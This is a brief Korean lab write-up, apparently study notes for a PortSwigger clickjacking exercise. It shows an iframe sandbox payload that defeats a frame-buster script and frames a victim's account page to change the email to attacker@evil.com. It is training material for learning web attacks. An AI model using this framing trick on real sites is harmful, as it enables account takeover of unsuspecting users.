# frame buster 스크립트가 있는 클릭재킹

- 원문: [Lab](https://portswigger.net/web-security/clickjacking/lab-frame-buster-script)
- 난이도: 🟢 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

frame buster 스크립트를 무력화하고 클릭재킹.

## 풀이

iframe에 sandbox를 주어 스크립트 기반 frame busting을 막는다.

```
<iframe sandbox="allow-forms" src="https://VICTIM/my-account?email=attacker@evil.com"></iframe>
```

## 포인트

- `allow-scripts`를 빼면 frame buster JS가 실행되지 않는다.
